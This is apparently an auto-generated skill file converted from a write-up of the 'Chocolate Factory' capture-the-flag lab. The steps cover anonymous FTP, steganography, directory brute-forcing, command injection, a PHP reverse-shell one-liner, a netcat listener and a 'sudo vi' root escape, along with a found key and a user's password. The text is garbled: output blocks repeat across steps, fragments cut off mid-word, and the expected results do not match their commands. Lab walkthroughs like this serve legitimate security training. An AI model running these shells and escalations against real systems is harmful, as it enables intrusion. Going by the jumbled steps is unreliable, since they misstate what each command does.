---
id: challenge-chocolate-factory-5ce422
name: Chocolate Factory
description: found port 21 ftp, port 22 ssh, port 80 http and more
category: web
triggers: [chocolate factory, xss, unknown, chocolate, factory]
tools: [gobuster, dirb, netcat, python, strings, steghide, tcpdump, john]
artifacts: [.jpg, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-4b62b3c588c8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Chocolate Factory

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-4b62b3c588c8.json` (`TECH-C19EF3C15A060EAD`)
**Source validation:** `imported`

## When to use

- Chocolate Factory
- xss
- Unknown

## Steps

### 1. ftp

Connected to {target_ip}. 220 (vsFTPd 3.0.3) Name ({target_ip}:kali): anonymous 331 Please specify the password. Password: 230 Login successful. Remote system type is UNIX. Using binary mode to transfer files. ftp> ls 229 Entering Extended Passive Mode (|||21456|) 150 Here comes the directory listing. rw-rw-r-- 1 1000 1000 208838 Sep 30 2020 gum_room.jpg 226 Directory send OK. ftp> get gum_room.jpg local: gum_room.jpg remote: gum_room.jpg 229 Entering Extended Passive Mode (|||52109|) 150 Openin Documented artifact: ftp {target_ip}

### 2. steghide

daemon:*:18380:0:99999:7::: bin:*:18380:0:99999:7::: sys:*:18380:0:99999:7::: sync:*:18380:0:99999:7::: games:*:18380:0:99999:7::: man:*:18380:0:99999:7::: lp:*:18380:0:99999:7::: mail:*:18380:0:99999:7::: news:*:18380:0:99999:7::: uucp:*:18380:0:99999:7::: proxy:*:18380:0:99999:7::: www-data:*:18380:0:99999:7::: backup:*:18380:0:99999:7::: list:*:18380:0:99999:7::: irc:*:18380:0:99999:7::: gnats:*:18380:0:99999:7::: nobody:*:18380:0:99999:7::: systemd-timesync:*:18380:0:99999:7::: systemd-netwo

```bash
steghide extract -sf gum_room.jpg
```

### 3. steghide (command 2)

daemon:*:18380:0:99999:7::: bin:*:18380:0:99999:7::: sys:*:18380:0:99999:7::: sync:*:18380:0:99999:7::: games:*:18380:0:99999:7::: man:*:18380:0:99999:7::: lp:*:18380:0:99999:7::: mail:*:18380:0:99999:7::: news:*:18380:0:99999:7::: uucp:*:18380:0:99999:7::: proxy:*:18380:0:99999:7::: www-data:*:18380:0:99999:7::: backup:*:18380:0:99999:7::: list:*:18380:0:99999:7::: irc:*:18380:0:99999:7::: gnats:*:18380:0:99999:7::: nobody:*:18380:0:99999:7::: systemd-timesync:*:18380:0:99999:7::: systemd-netwo

```bash
cat b64.txt | base64 -d
```

### 4. gobuster

/home.php (Status: 200) [Size: 569] we got command injection on this page kali machine laksdhfas congratulations you have found the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' Keep its safe copy id_rsa to kali machine

```bash
gobuster dir --url http://{target_ip} -w /usr/share/wordlists/dirb/common.txt -t 60 -k -x py,html,txt,php,tar,zip,old,bak
```

**Expected:** rlwrap nc -nlvp 4444 ... script -qc /bin/bash /dev/null ... nano charlie_key

### 5. gobuster (command 2)

/home.php (Status: 200) [Size: 569] we got command injection on this page kali machine laksdhfas congratulations you have found the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' Keep its safe copy id_rsa to kali machine Documented artifact: php -r '$sock=fsockopen("{target_ip}",4444);exec("/bin/sh -i &3 2>&3");'

**Expected:** rlwrap nc -nlvp 4444 ... script -qc /bin/bash /dev/null ... nano charlie_key

### 6. gobuster (command 3)

/home.php (Status: 200) [Size: 569] we got command injection on this page kali machine laksdhfas congratulations you have found the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' Keep its safe copy id_rsa to kali machine

```bash
strings key_rev_key
```

**Expected:** rlwrap nc -nlvp 4444 ... script -qc /bin/bash /dev/null ... nano charlie_key

### 7. priv esc

==(ALL : !root) NOPASSWD: /usr/bin/vi== enter key found print(mess)# python root.py Enter the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' _ _ _ _ _ Enter the key you found!*b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='* What is Charlie's password?*cn7824* change user to charlie *No answer needed* Enter the user flag*<REDACTED_FLAG>* Enter the root flag*<REDACTED_FLAG>* Documented artifact: sudo vi -c ':!/bin/sh' /dev/null

**Expected:** sudo -l

### 8. priv esc (command 2)

==(ALL : !root) NOPASSWD: /usr/bin/vi== enter key found print(mess)# python root.py Enter the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' _ _ _ _ _ Enter the key you found!*b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='* What is Charlie's password?*cn7824* change user to charlie *No answer needed* Enter the user flag*<REDACTED_FLAG>* Enter the root flag*<REDACTED_FLAG>*

```bash
cd /root
```

**Expected:** sudo -l

### 9. priv esc (command 3)

==(ALL : !root) NOPASSWD: /usr/bin/vi== enter key found print(mess)# python root.py Enter the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' _ _ _ _ _ Enter the key you found!*b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='* What is Charlie's password?*cn7824* change user to charlie *No answer needed* Enter the user flag*<REDACTED_FLAG>* Enter the root flag*<REDACTED_FLAG>*

```bash
python root.py
```

**Expected:** sudo -l

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
